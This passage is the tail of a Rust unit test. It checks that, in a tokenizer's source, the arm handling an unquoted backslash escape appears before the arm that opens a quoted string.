        let quote_open = r#"None if ch == '\'' || ch == '"'"#;
        let escape_pos = body
            .find(escape_arm)
            .expect("unquoted backslash must set escaped");
        let quote_pos = body.find(quote_open).expect("quote-open arm must remain");
        assert!(
            escape_pos < quote_pos,
            "unquoted \\\\ arm must appear before quote-open: {body}"
        );
    }
}
